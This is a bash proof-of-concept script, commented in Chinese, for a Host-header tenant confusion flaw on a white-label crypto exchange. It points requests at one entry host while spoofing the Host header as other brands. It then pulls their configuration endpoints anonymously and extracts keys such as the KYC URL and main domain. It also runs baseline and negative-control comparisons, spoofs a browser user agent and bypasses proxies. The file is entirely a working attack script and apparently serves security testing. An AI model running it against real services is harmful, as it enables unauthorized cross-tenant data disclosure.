#!/usr/bin/env bash
# 边缘按 Host 头选租户 —— 白标交易所跨品牌配置匿名读取
# 用法: ./host_header_tenant_config_leak.sh <ENTRY_HOST> <BRAND_HOST> [BRAND_HOST...]
# 注意: 有系统代理时必须 --noproxy '*'；SNI/URL 固定 ENTRY，只改 Host 头。

set -u
ENTRY="${1:?usage: $0 <ENTRY_HOST> <BRAND_HOST> [BRAND_HOST...]}"
shift
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36}"

fetch() {  # $1=host $2=path
  curl -sS --noproxy '*' --max-time 12 -A "$UA" \
       -H "Host: $1" -o /tmp/_hh_body.$$ -w '%{http_code} %{size_download}' \
       "https://${ENTRY}$2" 2>&1
  printf ' sha=%s\n' "$(sha256sum /tmp/_hh_body.$$ 2>/dev/null | cut -c1-16)"
}

PATHS="/uc/p/code/url /uc/p/country/list /pro/p/app/conf"

echo "== baseline (Host: $ENTRY) =="
for p in $PATHS; do
  printf '%-22s ' "$p"; fetch "$ENTRY" "$p"
done

for B in "$@"; do
  echo "== Host: $B =="
  for p in $PATHS; do
    printf '%-22s ' "$p"; fetch "$B" "$p"
  done
  # 关键字段抽样
  echo "-- /uc/p/code/url --"
  curl -sS --noproxy '*' --max-time 12 -A "$UA" -H "Host: $B" "https://${ENTRY}/uc/p/code/url"; echo
  echo "-- /pro/p/app/conf 关键键 --"
  curl -sS --noproxy '*' --max-time 12 -A "$UA" -H "Host: $B" "https://${ENTRY}/pro/p/app/conf" \
    | grep -Eo '"(main_domain_name|kyc_url|h5_url|android_google_download|customer_service)"[^,]{0,120}' | head -8
done

echo "== 阴性对照（应 != 上面的跨租户结果） =="
for H in localhost 127.0.0.1 invalid.local; do
  printf '%-14s ' "$H"
  curl -sS --noproxy '*' --max-time 8 -A "$UA" -H "Host: $H" -o /dev/null \
       -w '%{http_code} %{size_download}\n' "https://${ENTRY}/pro/p/app/conf" 2>&1 || echo "RST"
done
echo "-- 代理头不作为选择器（应回 baseline） --"
curl -sS --noproxy '*' -A "$UA" -H "Host: $ENTRY" -H "X-Forwarded-Host: ${1:-x}" \
     -o /dev/null -w '%{size_download}\n' "https://${ENTRY}/pro/p/app/conf"

rm -f /tmp/_hh_body.$$